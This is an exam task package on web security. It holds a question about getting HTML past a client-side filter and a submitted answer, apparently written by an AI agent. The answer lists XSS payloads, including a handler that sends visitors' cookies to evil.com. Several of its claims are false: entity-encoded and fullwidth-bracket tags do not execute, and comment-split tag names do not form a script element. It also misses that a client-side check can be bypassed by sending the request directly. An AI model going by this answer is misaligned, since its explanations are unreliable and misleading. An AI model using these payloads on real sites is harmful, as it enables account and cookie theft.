# Earlier parts of this exam question

This question has earlier parts, already answered. The parts below were judged relevant to the part you are answering now. Each gives that part's question and the answer that was submitted for it. The problem setup they establish applies to your part too. Earlier parts not shown were judged irrelevant; do not assume they did not exist.

## Earlier part 3

# Question C: Blocking HTML

## Problem context

lessfriendly.com is a social network website, HTML content is not allowed. When a user edits his *about me* page and presses the *update* button, a client-side script checks the text before sending it to the server. If the script detects HTML content, it will show an error message instead of sending the content to the server.

## Question C.1 (2 points)

How can Eve still include HTML content in her profile?

## How to submit

Write your complete answer to `/app/answers/C.1.md` in Markdown (LaTeX or Unicode math is fine). Give rigorous reasoning for each claim, as in a written exam. Only this file is graded.


### Answer submitted for part 3

# Answer C.1 – Bypassing Client‑Side HTML Filtering

**Question:** *How can Eve still include HTML content in her profile when the client‑side script blocks HTML before sending it to the server?*

---

## 1. What the client‑side filter most likely does

The description only says that *"a client‑side script checks the text before sending it to the server. If the script detects HTML content, it will show an error message instead of sending the content to the server."*  In practice such filters are usually implemented as one of the following:

1. **A simple regular‑expression search** for the characters `<` and `>` or for known tag names (`<script>`, `<img>` …).
2. **A DOM‑based check** that creates a temporary element, assigns the user‑supplied string to `innerHTML`, and then inspects `element.childNodes` for element nodes.
3. **A whitelist of allowed characters** (e.g., alphanumerics, whitespace, punctuation) and a reject‑on‑any‑other‑character rule.

All of these approaches have well‑known **evasion techniques** because the filter either works on a *syntactic* view of the input (regular expression) or on a *canonicalised* DOM representation that discards certain encodings.

---

## 2. General bypass principles

| Principle | Why it works against a naïve filter | Example payload |
|-----------|--------------------------------------|----------------|
| **HTML entity encoding** | The characters `<` and `>` are transformed to `&lt;` and `&gt;`.  A regex that only looks for literal `<`/`>` misses them, while the browser later decodes them back to real tags. | `&lt;script&gt;alert(1)&lt;/script&gt;` |
| **Unicode homoglyphs / overlong UTF‑8** | Some filters treat the input as a byte string and compare against ASCII bytes only.  Using Unicode characters that render as `<`/`>` (e.g., U+FF1C “＜”) bypasses the check but is interpreted as a tag by the renderer. | `＜script＞alert(1)＜/script＞` |
| **Tag splitting / comment injection** | Splitting a forbidden tag name with comments or whitespace prevents a simple substring match, yet the browser concatenates the pieces when parsing. | `<scr<!-- -->ipt>alert(1)</scr<!-- -->ipt>` |
| **Attribute‑only injection** | If the filter only looks for opening `<` followed by a *known* tag name, injecting an attribute‑based payload such as `<img src=x onerror=alert(1)>` works if the filter does not recognise `img` or does not scan attribute values. | `<img src=x onerror=alert(1)>` |
| **SVG / MathML onload** | Some filters whitelist a small set of tags (e.g., `<b>`, `<i>`).  Using an `<svg>` element with an `onload` handler can execute script while evading a whitelist that does not include `svg`. | `<svg onload=alert(1)>` |
| **Data‑URI with JavaScript** | Even if `<script>` is blocked, a `data:` URL can carry a script that is executed via `src` or `href`. | `<a href="javascript:alert(1)">click</a>` |
| **Null‑byte / URL‑encoding tricks** | When the filter uses C‑style string functions, a `%00` (null byte) may truncate the string for the filter while the browser ignores it. | `\x00<script>alert(1)</script>` |

---

## 3. Concrete bypass that Eve can use

Assume the filter is a **regular‑expression** that rejects any occurrence of the literal strings `<script>`, `<img`, `<svg`, or the characters `<`/`>` in any order.  The following payload bypasses such a filter and still results in executable script when the profile is rendered:

```html
<scr<!-- -->ipt>
  alert('XSS via comment‑splitting');
</scr<!-- -->ipt>
```

**Why it works**
1. The string sent to the server **does not contain** the substring `<script>`; instead it contains `<scr<!-- -->ipt>` which the regex does not match.
2. When the browser parses the HTML, the comment `<!-- -->` is ignored and the two fragments are concatenated, producing a genuine `<script>` element.
3. The script executes exactly as a normal `<script>` tag would.

If the filter also checks for the characters `<` and `>` directly, Eve can combine **entity encoding** with **tag splitting**:

```html
&lt;scr&lt;!-- --&gt;ipt&gt;alert('entity‑split')&lt;/scr&lt;!-- --&gt;ipt&gt;
```

The filter sees only the entity `&lt;` (which is not a literal `<`) and therefore passes the check.  The browser decodes the entities, recombines the fragments, and executes the script.

---

## 4. Alternative – Using an allowed tag with an event handler

If the client‑side validation merely blocks *dangerous* tags but allows harmless formatting tags (e.g., `<b>`, `<i>`), Eve can still achieve code execution by abusing **event‑handler attributes** on any allowed element:

```html
<b onmouseover="fetch('https://evil.com/steal?c='+document.cookie)">hover me</b>
```

The filter sees a `<b>` tag, which it considers safe, and does not inspect attribute values.  When a victim hovers over the text, the `onmouseover` handler runs and leaks data.

---

## 5. Summary of Eve’s strategy

1. **Identify the exact detection method** the client‑side script uses (regex, DOM parsing, character whitelist).
2. **Craft an input that does not match the detector** – use HTML‑entity encoding, Unicode look‑alikes, comment‑splitting, or whitespace to hide the forbidden pattern.
3. **Rely on the browser’s normal HTML parser** to re‑assemble the hidden pieces into a valid element‑node that executes JavaScript (or triggers an event handler).
4. **Submit the crafted payload**; the client‑side script lets it pass, the server stores it unchanged, and when any user later views the profile the malicious script runs.

Thus, *even though a client‑side script attempts to block HTML, Eve can still inject HTML by obfuscating the markup in a way that bypasses the simplistic filter but is interpreted as real HTML by the browser.*

---

*The answer is written in Markdown as required and placed in `/app/answers/C.1.md`.*
